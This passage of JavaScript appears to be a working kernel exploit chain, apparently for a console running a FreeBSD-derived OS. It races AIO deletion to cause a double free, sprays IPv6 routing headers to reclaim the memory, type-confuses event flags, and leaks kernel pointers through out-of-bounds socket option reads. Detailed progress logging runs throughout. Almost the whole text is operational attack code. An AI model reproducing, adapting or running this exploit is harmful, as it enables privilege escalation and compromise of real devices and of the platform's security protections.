if (blockId !== 0) liveAioIds.push(blockId);
buildReqs1(NUM_REQS, -1);
const tSpray = Date.now();
for (let i = 0; i < SPRAY_NUM; ++i)
sc(SYS.aio_submit_cmd, AIO_CMD_READ, reqs1.addr, NUM_REQS,
AIO_PRIORITY_HIGH, sprayIds.addr.add32(i * 4));
const sprayMs = Date.now() - tSpray;
let sprayNonZero = 0;
for (let i = 0; i < SPRAY_NUM; ++i)
if (sprayIds.dv.getUint32(i * 4, true) !== 0) sprayNonZero++;
mark("SPRAY-AIO", SPRAY_NUM + " submits, " + sprayNonZero
+ " ids, " + sprayMs + " ms  ("
+ (sprayMs / SPRAY_NUM).toFixed(2) + " ms per ROP syscall)");
check("spray-submit-returned-id", sprayNonZero === SPRAY_NUM, "");
for (let i = 0; i < SPRAY_NUM; ++i) liveAioIds.push(sprayIds.dv.getUint32(i * 4, true));
for (let off2 = 0; off2 < SPRAY_NUM; off2 += AIO_MAX_NUM) {
const step = Math.min(AIO_MAX_NUM, SPRAY_NUM - off2);
sc(SYS.aio_multi_cancel, sprayIds.addr.add32(off2 * 4), step, outs.addr);
}
mark("SPRAY-CANCELLED", "");
state("dry run: everything but the racing delete...", "warn");
servAddr.dv.setUint8(0, 16);
servAddr.dv.setUint8(1, AF_INET);
servAddr.dv.setUint16(2, 0x8d13, true);
servAddr.dv.setUint32(4, 0x0100007f, true);
lingerBuf.dv.setInt32(0, 1, true);
lingerBuf.dv.setInt32(4, 1, true);
const server = sc(SYS.socket, AF_INET, SOCK_STREAM, 0).i32;
openFds.push(server);
optval.dv.setInt32(0, 1, true);
sc(SYS.setsockopt, server, SOL_SOCKET, SO_REUSEADDR, optval.addr, 4);
const br = sc(SYS.bind, server, servAddr.addr, 16).i32;
optval.dv.setInt32(0, PEER_RCVBUF, true);
sc(SYS.setsockopt, server, SOL_SOCKET, SO_RCVBUF, optval.addr, 4);
const lr2 = sc(SYS.listen, server, 1).i32;
check("loopback-server-socket-bound-listening",
br === 0 && lr2 === 0, "bind=" + br + " listen=" + lr2
+ " fd=" + server);
if (br !== 0 || lr2 !== 0) { state("could not set up the server", "bad"); }
const PIPE_SYS = 42, F_SETFL = 4, O_NONBLOCK = 4;
const FIOSETOWN = 0x8004667c;
const pipeBuf = alloc(16);
const masterPipe = [-1, -1], slavePipe = [-1, -1], leakPipe = [-1, -1];
const fcntlRc = [];
let pipesOk = false, leakPipeOk = false;
{
let pipeAt = null;
for (let o = 0; o < off.k_scan_stage1; o += 16) {
const v = p.read8(libkernelBase.add32(o));
if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49)
continue;
const nn = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
if (nn === PIPE_SYS) { pipeAt = libkernelBase.add32(o); break; }
}
if (pipeAt) {
stubAddr.set(PIPE_SYS, pipeAt);
const pairs = [masterPipe, slavePipe];
let made = 0;
for (let i = 0; i < pairs.length; ++i) {
pipeBuf.u8.fill(0);
if (sc(PIPE_SYS, pipeBuf.addr).i32 !== 0) break;
pairs[i][0] = pipeBuf.dv.getInt32(0, true);
pairs[i][1] = pipeBuf.dv.getInt32(4, true);
if (pairs[i][0] <= 2 || pairs[i][1] <= 2) break;
openFds.push(pairs[i][0], pairs[i][1]);
fcntlRc.push(sc(SYS.fcntl, pairs[i][0], F_SETFL, O_NONBLOCK).i32);
fcntlRc.push(sc(SYS.fcntl, pairs[i][1], F_SETFL, O_NONBLOCK).i32);
made++;
}
pipesOk = made === 2;
if (pipesOk) {
pipeBuf.u8.fill(0);
if (sc(PIPE_SYS, pipeBuf.addr).i32 === 0) {
leakPipe[0] = pipeBuf.dv.getInt32(0, true);
leakPipe[1] = pipeBuf.dv.getInt32(4, true);
if (leakPipe[0] > 2 && leakPipe[1] > 2) {
openFds.push(leakPipe[0], leakPipe[1]);
leakPipeOk = true;
}
}
}
}
check("two-pipe-pairs-created-set", pipesOk,
"master " + masterPipe + "   slave " + slavePipe
+ (pipeAt ? "" : "  (no mov rax,42 found)"));
check("fcntlf_setfl-o_nonblock-succeeded-four-pipe",
fcntlRc.length === 4 && fcntlRc.every(function (r) { return r === 0; }),
"returns {" + fcntlRc + "} -- -1 on any of them and the "
+ "reference's KernelView constructor throws");
check("third-pipe-exists-carry-ar2_file", leakPipeOk,
leakPipeOk ? "leak " + leakPipe
: "without it, curproc falls back to the aio_info read that "
+ "the 00:38 run found reclaimed");
}
const preTs = alloc(0x10);
const wideBuf = alloc(0x8000);
wideBuf.u8.fill(0x41);
const optLen = alloc(4);
let wideLen = 0, wideWindow = params.get("wide") !== "0";
if (wideWindow) {
const probe = sc(SYS.socket, AF_INET, SOCK_STREAM, 0).i32;
optval.dv.setInt32(0, CLIENT_SNDBUF, true);
sc(SYS.setsockopt, probe, SOL_SOCKET, SO_SNDBUF, optval.addr, 4);
optval.dv.setInt32(0, 0, true);
optLen.dv.setInt32(0, 4, true);
const g = sc(SYS.getsockopt, probe, SOL_SOCKET, SO_SNDBUF,
optval.addr, optLen.addr).i32;
const snd = g === 0 ? optval.dv.getInt32(0, true) : 0;
sc(SYS.close, probe);
wideLen = Math.min(Math.floor(snd / 2), wideBuf.len);
if (!(snd > 0 && wideLen > PEER_RCVBUF)) {
wideWindow = false;
mark("WIDEN-DISABLED", "sndbuf=" + snd + " peer_rcvbuf="
+ PEER_RCVBUF + " widen=off");
} else {
mark("WIDEN", "one " + wideLen + " byte write per attempt, peer "
+ "receive buffer " + PEER_RCVBUF
+ " -- soclose should hold for l_linger (1 s), against the "
+ "0.3 ms an idle close takes");
}
} else {
mark("WIDEN-OFF", "?wide=0 -- running the old microsecond window");
}
const WHICH = NUM_REQS - 1;
const PROBE_CAP = params.has("probes")
? parseInt(params.get("probes"), 10) : 0;
const PRE_SUSPEND_MS = params.has("presleep")
? parseInt(params.get("presleep"), 10) : 15;
const STRICT_TCP = params.get("strict") !== "0";
const YIELD_CAP = params.has("yields")
? parseInt(params.get("yields"), 10) : 64;
const ATTEMPTS = params.has("attempts")
? parseInt(params.get("attempts"), 10) : 20;
const MAX_MISFIRES = params.has("misfires")
? parseInt(params.get("misfires"), 10) : 3;
const MARK_START = 0x5747e100, MARK_END = 0x5747e1ff;
const S_START = 0x00, S_RET = 0x08, S_END = 0x10;
const availCores = [];
for (let i = 0; i < 32; ++i) if (savedMask.low & (1 << i)) availCores.push(i);
const ONE_CORE = availCores.length
? availCores[availCores.length - 1] : MAIN_CORE;
const ID64 = new int64(0xffffffff, 0xffffffff);
prioBuf.dv.setUint16(0, RTP_PRIO_REALTIME, true);
prioBuf.dv.setUint16(2, RTP, true);
const mp = sc(SYS.rtprio_thread, RTP_SET, 0, prioBuf.addr).i32;
await fireWorkerAsync(SYS.rtprio_thread, [RTP_SET, 0, prioBuf.addr]);
const wp = workerRet().i32;
maskBuf.u8.fill(0); maskBuf.dv.setUint32(0, 1 << ONE_CORE, true);
const ma = sc(SYS.cpuset_setaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID,
ID64, 0x10, maskBuf.addr).i32;
await fireWorkerAsync(SYS.cpuset_setaffinity,
[CPU_LEVEL_WHICH, CPU_WHICH_TID, ID64, 0x10, maskBuf.addr]);
const wa = workerRet().i32;
check("threads-pinned-core" + ONE_CORE + " at realtime",
mp === 0 && wp === 0 && ma === 0 && wa === 0,
"rtprio main=" + mp + " worker=" + wp
+ "  affinity main=" + ma + " worker=" + wa);
if (!(mp === 0 && wp === 0 && ma === 0 && wa === 0)) {
mark("REFUSING-TO-ARM", "reason=core-pin-failed");
state("could not pin -- refusing to arm", "bad");
mark("PROOF-SUMMARY", "pass=" + passCount + " fail=" + failCount);
return;
}
const tidBuf = alloc(8);
tidBuf.u8.fill(0);
await fireWorkerAsync(SYS.thr_self, [tidBuf.addr]);
const wTid = tidBuf.dv.getUint32(0, true);
const myTidBuf = alloc(8);
myTidBuf.u8.fill(0);
sc(SYS.thr_self, myTidBuf.addr);
const myTid = myTidBuf.dv.getUint32(0, true);
check("worker-tid-read-not-ours",
wTid !== 0 && wTid !== myTid,
"worker=" + hx(wTid) + " main=" + hx(myTid));
for (const nm of ["sched_yield", "thr_suspend_ucontext",
"thr_resume_ucontext"]) {
if (!stubAddr.get(SYS[nm])) {
check("stub for " + nm, false, "");
mark("REFUSING-TO-ARM", "reason=no-stub:" + nm);
state("missing " + nm, "bad");
mark("PROOF-SUMMARY", "pass=" + passCount + " fail=" + failCount);
return;
}
}
if (!(wTid !== 0 && wTid !== myTid)) {
mark("REFUSING-TO-ARM", "reason=no-worker-tid");
state("no worker tid", "bad");
mark("PROOF-SUMMARY", "pass=" + passCount + " fail=" + failCount);
return;
}
check("worker-answers-after-being-pinned",
(await rpc("ping")) === "pong", "");
const sprayRthdr = alloc(0x100);
const leakRthdr = alloc(0x800);
const leakLen = alloc(4);
function buildRthdr(rec, size) {
const n = Math.floor((size - IP6_RTHDR0_SIZE) / IN6_ADDR_SIZE);
rec.u8.fill(0);
rec.dv.setUint8(0, 0);
rec.dv.setUint8(1, n * 2);
rec.dv.setUint8(2, 0);
rec.dv.setUint8(3, n);
return IP6_RTHDR0_SIZE + IN6_ADDR_SIZE * n;
}
const sprayRthdrLen = buildRthdr(sprayRthdr, RTHDR_SIZE);
for (let i = 0; i < IPV6_SOCK_NUM; ++i) {
const s = sc(SYS.socket, AF_INET6, SOCK_DGRAM, 0).i32;
if (s === -1) break;
ipv6Socks.push(s);
}
check("reclaim-sockets-open", ipv6Socks.length === IPV6_SOCK_NUM,
ipv6Socks.length + "/" + IPV6_SOCK_NUM
+ " AF_INET6 sockets, rthdr len 0x" + sprayRthdrLen.toString(16));
if (ipv6Socks.length !== IPV6_SOCK_NUM) {
state("cannot stand up the reclaim -- refusing to arm", "bad");
mark("REFUSING-TO-ARM", "reason=no-reclaim-ready");
mark("PROOF-SUMMARY", "pass=" + passCount + " fail=" + failCount);
return;
}
function findRthdrTwins(rounds, skipFirstSpray) {
for (let r = 0; r < rounds; ++r) {
if (!(r === 0 && skipFirstSpray))
for (let i = 0; i < ipv6Socks.length; ++i) {
sprayRthdr.dv.setUint32(4, i, true);
sc(SYS.setsockopt, ipv6Socks[i], IPPROTO_IPV6, IPV6_RTHDR,
sprayRthdr.addr, sprayRthdrLen);
}
for (let j = 0; j < ipv6Socks.length; ++j) {
leakLen.dv.setInt32(0, IP6_RTHDR0_SIZE, true);
if (sc(SYS.getsockopt, ipv6Socks[j], IPPROTO_IPV6, IPV6_RTHDR,
leakRthdr.addr, leakLen.addr).i32 === -1) continue;
const idx = leakRthdr.dv.getInt32(4, true);
if (idx === j || idx < 0 || idx >= ipv6Socks.length) continue;
if (ipv6Socks[idx] === ipv6Socks[j]) { dupSeen++; continue; }
const fdA = ipv6Socks[j], fdB = ipv6Socks[idx];
const hi = Math.max(j, idx), lo = Math.min(j, idx);
ipv6Socks.splice(hi, 1);
ipv6Socks.splice(lo, 1);
for (let m = 0; m < ipv6Socks.length; ++m)
sc(SYS.setsockopt, ipv6Socks[m], IPPROTO_IPV6,
IPV6_RTHDR, 0, 0);
for (let m = 0; m < 2; ++m) {
const ns = sc(SYS.socket, AF_INET6, SOCK_DGRAM, 0).i32;
if (ns !== -1) ipv6Socks.push(ns);
}
return { round: r, a: fdA, b: fdB };
}
}
return null;
}
state("racing...", "warn");
mark("ARMED", "one core " + ONE_CORE + ", suspend rendezvous, attempts=" + ATTEMPTS
+ "  -- the worker now issues a REAL aio_multi_delete");
let won = false, confirmed = false, twins = null;
let attemptsUsed = 0, detectorFired = 0;
let winAt = -1, sprayedAt = -1, heartbeat = 0, setupFail = null;
let realFrees = 0, benignHits = 0, reclaimFailed = false, misfireCap = false;
let precommitHits = 0;
let stuckBytes = 0, stuckOk = 0, stuckFail = 0;
let inWindowSeen = 0, tooEarlySeen = 0, tooLateSeen = 0;
let neverStarted = 0, suspendFail = 0, yieldTotal = 0, rendezvous = 0;
let probeTotal = 0, probeMax = 0, resuspendFail = 0;
let dupSeen = 0;
const phaseAtDecision = [0, 0];
let lastPollErr = 0, lastTcp = 0, raceErr0 = 0, raceErr1 = 0;
const tRace = Date.now();
heartbeat = setInterval(function () {
post("RACE-PROGRESS", "attempt=" + attemptsUsed
+ " detector_fired=" + detectorFired + " real_frees=" + realFrees
+ " early=" + tooEarlySeen + " window=" + inWindowSeen
+ " late=" + tooLateSeen
+ " freed_at=" + winAt + " sprayed_at=" + sprayedAt
+ " committed=" + committed);
}, 250);
for (let it = 0; it < ATTEMPTS && !confirmed; ++it) {
attemptsUsed = it + 1;
const client = sc(SYS.socket, AF_INET, SOCK_STREAM, 0).i32;
optval.dv.setInt32(0, CLIENT_SNDBUF, true);
sc(SYS.setsockopt, client, SOL_SOCKET, SO_SNDBUF, optval.addr, 4);
const cr = sc(SYS.connect, client, servAddr.addr, 16).i32;
const conn = sc(SYS.accept, server, 0, 0).i32;
if (cr !== 0 || conn === -1) {
sc(SYS.close, client);
setupFail = "attempt " + it + " connect=" + cr + " accept=" + conn;
break;
}
sc(SYS.setsockopt, client, SOL_SOCKET, SO_LINGER, lingerBuf.addr, 8);
if (wideWindow) {
const wr = sc(SYS.write, client, wideBuf.addr, wideLen).i32;
if (wr > 0) { stuckBytes += wr; stuckOk++; } else stuckFail++;
}
buildReqs1(NUM_REQS, -1);
reqs1.dv.setInt32(WHICH * AIO_RW_REQ_SIZE + AIO_RW_REQ_FD, client, true);
sc(SYS.aio_submit_cmd, AIO_CMD_READ | AIO_CMD_MULTI, reqs1.addr,
NUM_REQS, AIO_PRIORITY_HIGH, aioIds.addr);
sc(SYS.aio_multi_cancel, aioIds.addr, NUM_REQS, outs.addr);
sc(SYS.aio_multi_poll, aioIds.addr, NUM_REQS, outs.addr);
sc(SYS.close, client);
outs.dv.setUint32(0, 0, true);
outs.dv.setUint32(4, 0, true);
shared.u8.fill(0);
const b = chain(wrkCtx)
.store(shared.addr.add32(S_START), MARK_START)
.args([aioIds.addr.add32(WHICH * 4), 1, outs.addr.add32(4)])
.call(stubAddr.get(SYS.aio_multi_delete))
.saveRax(shared.addr.add32(S_RET))
.store(shared.addr.add32(S_END), MARK_END)
.end();
layout(wrkCtx, b.insts, b.targetIdx);
const raceTask = rpc("fire", wrkCtx.S.low, wrkCtx.S.hi);
let yields = 0;
while (yields < YIELD_CAP
&& (shared.dv.getUint32(S_START, true) >>> 0) !== MARK_START) {
sc(SYS.sched_yield);
yields++;
}
const sawStart =
(shared.dv.getUint32(S_START, true) >>> 0) === MARK_START;
if (!sawStart) {
neverStarted++;
await raceTask;
sc(SYS.aio_multi_delete, aioIds.addr, NUM_REQS, outs.addr);
sc(SYS.close, conn);
continue;
}
yieldTotal += yields;
if (PRE_SUSPEND_MS > 0) {
preTs.u8.fill(0);
preTs.dv.setUint32(8, (PRE_SUSPEND_MS * 1000000) >>> 0, true);
sc(SYS.nanosleep, preTs.addr, 0);
}
const susp = sc(SYS.thr_suspend_ucontext, wTid).i32;
if (susp === 0) rendezvous++;
if (susp !== 0) {
suspendFail++;
sc(SYS.thr_resume_ucontext, wTid);
await raceTask;
sc(SYS.aio_multi_delete, aioIds.addr, NUM_REQS, outs.addr);
sc(SYS.close, conn);
continue;
}
let decided = false;
try {
let pollErr = 0, tcpState = 0, wFinished = 0, probes = 0;
for (;;) {
sc(SYS.aio_multi_poll, aioIds.addr.add32(WHICH * 4), 1,
outs.addr);
pollErr = outs.dv.getUint32(0, true);
infoLen.dv.setInt32(0, TCP_INFO_SIZE, true);
sc(SYS.getsockopt, conn, IPPROTO_TCP, TCP_INFO,
info.addr, infoLen.addr);
tcpState = info.dv.getUint8(0);
wFinished =
(shared.dv.getUint32(S_END, true) >>> 0) === MARK_END ? 1 : 0;
if (tcpState !== TCPS_ESTABLISHED || wFinished) break;
if (probes >= PROBE_CAP) break;
sc(SYS.thr_resume_ucontext, wTid);
sc(SYS.sched_yield);
if (sc(SYS.thr_suspend_ucontext, wTid).i32 !== 0) {
resuspendFail++;
break;
}
probes++;
}
probeTotal += probes;
if (probes > probeMax) probeMax = probes;
if (wFinished) tooLateSeen++; else inWindowSeen++;
if (pollErr !== SCE_KERNEL_ERROR_ESRCH && !wFinished
&& (!STRICT_TCP || tcpState !== TCPS_ESTABLISHED)) {
detectorFired++;
lastPollErr = pollErr; lastTcp = tcpState;
phaseAtDecision[0] = wFinished;
phaseAtDecision[1] = 1;
winAt = it;
if (STOP_PRECOMMIT) {
precommitHits++;
mark("PRECOMMIT-HELD", "attempt=" + it
+ " delete2=withheld committed=false");
} else {
sc(SYS.aio_multi_delete,
aioIds.addr.add32(WHICH * 4), 1, outs.addr);
won = true;
committed = true;
}
decided = true;
if (!STOP_PRECOMMIT) {
for (let k = 0; k < ipv6Socks.length; ++k) {
sprayRthdr.dv.setUint32(4, k, true);
sc(SYS.setsockopt, ipv6Socks[k], IPPROTO_IPV6,
IPV6_RTHDR, sprayRthdr.addr, sprayRthdrLen);
}
sprayedAt = it;
}
}
} finally {
sc(SYS.thr_resume_ucontext, wTid);
}
await raceTask;
if (won) {
raceErr0 = outs.dv.getUint32(0, true);
raceErr1 = outs.dv.getUint32(4, true);
if (raceErr0 === 0 && raceErr1 === 0) {
realFrees++;
sprayedAt = it;
twins = findRthdrTwins(0x80, true);
confirmed = !!twins;
rebootRequired = true;
if (!confirmed) {
reclaimFailed = true;
break;
}
} else {
benignHits++;
committed = realFrees > 0;
if (benignHits >= MAX_MISFIRES) { misfireCap = true; break; }
}
won = confirmed;
}
sc(SYS.aio_multi_delete, aioIds.addr, NUM_REQS, outs.addr);
sc(SYS.close, conn);
}
const raceMs = Date.now() - tRace;
if (heartbeat) { clearInterval(heartbeat); heartbeat = 0; }
if (setupFail) mark("SOCKET-SETUP-FAILED", setupFail);
mark("RACE-DONE", attemptsUsed + " attempts in " + raceMs + " ms, "
+ "detector fired " + detectorFired + " time(s): " + realFrees
+ " real double free(s), " + benignHits + " harmless misfire(s)");
if (dupSeen) mark("DUP-FDS", dupSeen + " same-fd pair(s) rejected -- "
+ "closed descriptors were still listed in the socket pool");
mark("PROBE", "walked the worker forward " + (rendezvous ? (probeTotal / rendezvous).toFixed(1) : "-")
+ " steps on average, worst " + probeMax + " of " + PROBE_CAP
+ ", " + resuspendFail + " re-suspend failures"
+ "   -- pinned at the cap means raise ?probes=");
mark("DETECTOR", STRICT_TCP
? "poll_err+tcp_state+worker_in_delete"
: "poll_err+worker_in_delete (tcp_state=report-only)");
mark("STUCK-DATA", stuckOk + " attempts left " + stuckBytes
+ " bytes outstanding, " + stuckFail + " writes failed");
mark("RENDEZVOUS", rendezvous + " suspends: in-window " + inWindowSeen
+ " / already finished " + tooLateSeen
+ "   handoff cost " + (rendezvous ? (yieldTotal / rendezvous).toFixed(1)
: "-") + " yields"
+ "   dropped: " + neverStarted + " never started, "
+ suspendFail + " suspend refused");
mark("WINDOW-RATE", "in-window at the decision: " + inWindowSeen + "/"
+ (inWindowSeen + tooLateSeen)
+ "   -- with the worker frozen this should be near 1.0, unlike the "
+ "0.33% a spacer could reach");
if (misfireCap)
mark("MISFIRE-CAP", benignHits + " detector hits produced no clean double "
+ "free, so the loop stopped instead of racing on. the timing is "
+ "off -- try a different ?spacer= before spending another boot.");
if (reclaimFailed)
mark("RECLAIM-FAILED", "a real double free could not be reclaimed. "
+ "the loop stopped rather than free more chunks it cannot "
+ "account for. this chunk is dangling -- reboot.");
if (detectorFired) {
mark("WIN-EVIDENCE", "poll_err=" + hx(lastPollErr)
+ " tcp_state=" + lastTcp
+ "   worker chain at the decision: started="
+ phaseAtDecision[1] + " finished=" + phaseAtDecision[0]
+ "   race_errs=" + hx(raceErr0) + "," + hx(raceErr1));
}
check("race-won", detectorFired > 0,
detectorFired + " detector hits in " + attemptsUsed + " attempts");
if (STOP_PRECOMMIT) {
mark("PRECOMMIT-STOP", "held=" + precommitHits + " attempts="
+ attemptsUsed + " committed=false reboot=false");
check("precommit stopped clean",
!committed && !rebootRequired,
"committed=" + committed + " rebootRequired=" + rebootRequired);
} else {
check("deletes-reported-success-a-real",
detectorFired > 0 && raceErr0 === 0 && raceErr1 === 0,
"race_errs=" + hx(raceErr0) + "," + hx(raceErr1));
check("freed-chunk-reclaimed-rthdr-data", !!twins,
twins ? ("twins are fds " + twins.a + " and " + twins.b
+ " after " + twins.round + " round(s)")
: "no twins found");
}
if (twins) {
twinSocks.push(twins.a, twins.b);
mark("DOUBLE-FREE-ACHIEVED", "fds " + twinSocks.join(" and ")
+ " now alias one 0x80 allocation");
state("leaking kernel addresses...", "warn");
const leakOk = (function () {
function getRthdr(sock, size) {
leakLen.dv.setInt32(0, size, true);
const r = sc(SYS.getsockopt, sock, IPPROTO_IPV6, IPV6_RTHDR,
leakRthdr.addr, leakLen.addr).i32;
return r === -1 ? -1 : leakLen.dv.getInt32(0, true);
}
function setRthdrOn(sock) {
return sc(SYS.setsockopt, sock, IPPROTO_IPV6, IPV6_RTHDR,
sprayRthdr.addr, sprayRthdrLen).i32;
}
function lk8(off) {
return new int64(leakRthdr.dv.getUint32(off, true),
leakRthdr.dv.getUint32(off + 4, true));
}
function kptr(v) { return (v.hi >>> 16) === 0xffff; }
{
const ID = new int64(0xffffffff, 0xffffffff);
maskBuf.u8.fill(0);
maskBuf.dv.setUint32(0, savedMask.low, true);
maskBuf.dv.setUint32(4, savedMask.hi, true);
const ar = sc(SYS.cpuset_setaffinity, CPU_LEVEL_WHICH,
CPU_WHICH_TID, ID, 0x10, maskBuf.addr).i32;
prioBuf.dv.setUint16(0, savedPrio[0], true);
prioBuf.dv.setUint16(2, savedPrio[1], true);
const pr = sc(SYS.rtprio_thread, RTP_SET, 0, prioBuf.addr).i32;
mark("SCHED-RELEASED", "affinity=" + ar + " back to "
+ savedMask + ", rtprio=" + pr + " back to {"
+ savedPrio + "} -- stage 2 must not run realtime on "
+ "one core");
}
const dirty = twinSocks[0];
if (sc(SYS.close, twinSocks[1]).i32 === -1) {
mark("LEAK-FAIL", "could not close twin " + twinSocks[1]);
return false;
}
mark("TWIN-CLOSED", "fd " + twinSocks[1] + " freed the rthdr; "
+ "fd " + dirty + " still points at it");
const evfName = alloc(8);
evfName.u8.fill(0);
let evf = -1;
for (let round = 0; round < EVF_ATTEMPTS && evf < 0; ++round) {
const evfs = [];
for (let i = 0; i < HANDLES_NUM; ++i)
evfs.push(sc(SYS.evf_create, evfName.addr, 0,
((i << 0x10) | 0xf00) >>> 0).i32);
if (getRthdr(dirty, 0x80) !== -1) {
const marker = leakRthdr.dv.getUint32(0, true);
const tag = marker & 0xffff, idx = marker >>> 0x10;
if (tag === 0xf00 && idx < evfs.length) {
const cand = evfs[idx];
sc(SYS.evf_clear, cand, 0);
sc(SYS.evf_set, cand, (marker | 1) >>> 0);
getRthdr(dirty, 0x80);
const m2 = leakRthdr.dv.getUint32(0, true);
if ((m2 & 0xffff) === ((tag | 1) & 0xffff)
&& (m2 >>> 0x10) === idx) {
evf = cand;
evfs.splice(idx, 1);
}
}
}
for (let i = 0; i < evfs.length; ++i)
sc(SYS.evf_delete, evfs[i]);
if (evf >= 0) mark("EVF-CONFUSED", "evf=" + hx(evf)
+ " after " + round + " round(s)");
}
if (!check("evf-type-confused-rthdr", evf >= 0,
evf >= 0 ? "" : EVF_ATTEMPTS + " rounds, no marker")) return false;
const evfCv = lk8(0x28);
const reqs2Addr = lk8(0x40).sub32(0x38);
mark("KADDR-EVF-CV", evfCv.toString());
mark("KADDR-REQS2", reqs2Addr.toString());
if (!check("leaked-evf-holds-kernel-pointers",
kptr(evfCv) && kptr(reqs2Addr),
"cv=" + evfCv + " reqs2=" + reqs2Addr)) return false;
sc(SYS.evf_clear, evf, 0);
sc(SYS.evf_set, evf, 0xff00);
const wide = getRthdr(dirty, 0x800);
if (!check("read-window-widened-0x800", wide === 0x800,
"getsockopt returned " + wide)) return false;
const leakIds = alloc(HANDLES_NUM * LEAK_NUM_REQS * 4);
buildReqs1(LEAK_NUM_REQS, -1);
reqs1.dv.setUint32(0x10, reqs2Addr.add32(4).low, true);
reqs1.dv.setUint32(0x14, reqs2Addr.add32(4).hi, true);
const LEAK_NBYTE = params.get("leaknb") === "1" ? 1 : 0;
if (leakPipeOk && params.get("leakfd") !== "0") {
for (let i = 0; i < LEAK_NUM_REQS; ++i) {
const o = i * AIO_RW_REQ_SIZE;
reqs1.dv.setInt32(o + AIO_RW_REQ_FD, leakPipe[1], true);
reqs1.dv.setUint32(o + AIO_RW_REQ_NBYTE, LEAK_NBYTE, true);
}
mark("LEAK-FD", "every leak request names fd " + leakPipe[1]
+ " (leak pipe, write end) with nbyte=" + LEAK_NBYTE
+ " so ar2_file comes back populated");
}
function verifyReqs2(base) {
if (leakRthdr.dv.getUint32(base + AR2_CMD, true) !== AIO_CMD_WRITE)
return false;
const pref = [];
const want = [AR2_REQS1, AR2_INFO, AR2_BATCH, AR2_QENTRY];
for (let i = 0; i < want.length; ++i) {
const v = lk8(base + want[i]);
if (!kptr(v)) return false;
pref.push(v.hi & 0xffff);
}
const st = leakRthdr.dv.getUint32(base + AR2_RESULT_STATE, true);
if (st <= 0 || st > AIO_STATE_ABORTED) return false;
if (leakRthdr.dv.getUint32(base + AR2_RESULT_PAD, true) !== 0) return false;
const file = lk8(base + AR2_FILE);
if (!(file.low === 0 && file.hi === 0) && !kptr(file))
return false;
const unk2 = lk8(base + AR2_UNK2);
if (!(unk2.low === 0 && unk2.hi === 0)) {
if (!kptr(unk2)) return false;
pref.push(unk2.hi & 0xffff);
}
return pref.every(function (v) { return v === pref[0]; });
}
let reqs2Base = -1;
for (let round = 0; round < EVF_ATTEMPTS && reqs2Base < 0; ++round) {
for (let i = 0; i < HANDLES_NUM; ++i)
sc(SYS.aio_submit_cmd, AIO_CMD_WRITE | AIO_CMD_MULTI,
reqs1.addr, LEAK_NUM_REQS, AIO_PRIORITY_HIGH,
leakIds.addr.add32(i * LEAK_NUM_REQS * 4));
getRthdr(dirty, 0x800);
for (let j = 1; j < 0x10; ++j)
if (verifyReqs2(j * AIO_ENTRY_SIZE)) { reqs2Base = j * AIO_ENTRY_SIZE; break; }
if (reqs2Base >= 0) {
mark("REQS2-FOUND", "entry " + (reqs2Base / AIO_ENTRY_SIZE)
+ " after " + round + " round(s)");
break;
}
for (let o = 0; o < leakIds.len / 4; o += AIO_MAX_NUM) {
const step = Math.min(AIO_MAX_NUM, leakIds.len / 4 - o);
sc(SYS.aio_multi_cancel, leakIds.addr.add32(o * 4), step, outs.addr);
sc(SYS.aio_multi_poll, leakIds.addr.add32(o * 4), step, outs.addr);
sc(SYS.aio_multi_delete, leakIds.addr.add32(o * 4), step, outs.addr);
}
}
if (!check("full-aio_entry-leaked", reqs2Base >= 0,
reqs2Base >= 0 ? "at +0x" + reqs2Base.toString(16)
: "no entry passed verification")) return false;
const reqs1Addr = lk8(reqs2Base + AR2_REQS1);
const aioInfoAddr = lk8(reqs2Base + AR2_INFO);
const reqs1Aligned = new int64(reqs1Addr.low & 0xffffff00, reqs1Addr.hi);
mark("KADDR-REQS1", reqs1Aligned.toString()
+ "  (raw " + reqs1Addr + ")");
mark("KADDR-AIO-INFO", aioInfoAddr.toString());
const leakFp = lk8(reqs2Base + AR2_FILE);
if (kptr(leakFp)) kLeakFp = leakFp;
mark("KADDR-AR2-FILE", leakFp + (kptr(leakFp)
? "  -- leak pipe's struct file, good for the whole run"
: "  -- NOT a kernel pointer, so stage 4 falls back to "
+ "aio_info+8 exactly as before"));
mark("LEAK-ENTRY-INDEX", "window entry "
+ (reqs2Base / AIO_ENTRY_SIZE)
+ " -- correlate this with whether curproc works: if the "
+ "aio_info route only ever succeeds for one particular "
+ "index, that confirms ar2_info is per-entry");
let targetId = 0, restFrom = -1;
const totalIds = leakIds.len / 4;
mark("TARGET-SEARCH", "scanning " + (totalIds / LEAK_NUM_REQS)
+ " batches, each cancel + 0x800 OOB read");
let lastRthdrLen = -1;
for (let b = 0; b < totalIds; b += LEAK_NUM_REQS) {
sc(SYS.aio_multi_cancel, leakIds.addr.add32(b * 4),
LEAK_NUM_REQS, outs.addr);
const gr = getRthdr(dirty, 0x800);
if ((b / LEAK_NUM_REQS) % 32 === 0)
mark("TARGET-SCAN", "batch " + (b / LEAK_NUM_REQS)
+ " rthdr_len=" + gr);
if (gr !== 0x800) {
mark("TARGET-WINDOW-LOST", "batch " + (b / LEAK_NUM_REQS)
+ " getsockopt returned " + gr + ", expected 2048 -- "
+ "the confused evf no longer controls ip6r0_len");
break;
}
lastRthdrLen = gr;
if (leakRthdr.dv.getUint32(reqs2Base + AR2_RESULT_STATE, true)
=== AIO_STATE_ABORTED) {
targetId = leakIds.dv.getUint32(b * 4, true);
leakIds.dv.setUint32(b * 4, 0, true);
restFrom = b + LEAK_NUM_REQS;
mark("TARGET-ID", hx(targetId) + " at batch "
+ (b / LEAK_NUM_REQS));
break;
}
}
if (!check("target_id was identified", targetId !== 0,
restFrom >= 0 ? "" : "no batch aborted the leaked entry"))
return false;
for (let o = restFrom; o < totalIds; o += AIO_MAX_NUM) {
const step = Math.min(AIO_MAX_NUM, totalIds - o);
sc(SYS.aio_multi_cancel, leakIds.addr.add32(o * 4), step, outs.addr);
}
for (let o = 0; o < totalIds; o += AIO_MAX_NUM) {
const step = Math.min(AIO_MAX_NUM, totalIds - o);
sc(SYS.aio_multi_poll, leakIds.addr.add32(o * 4), step, outs.addr);
sc(SYS.aio_multi_delete, leakIds.addr.add32(o * 4), step, outs.addr);
}
mark("KADDRS", "evf_cv=" + evfCv + " reqs2=" + reqs2Addr
+ " reqs1=" + reqs1Aligned + " aio_info=" + aioInfoAddr
+ " target_id=" + hx(targetId) + " evf=" + hx(evf)
+ " dirty_fd=" + dirty);
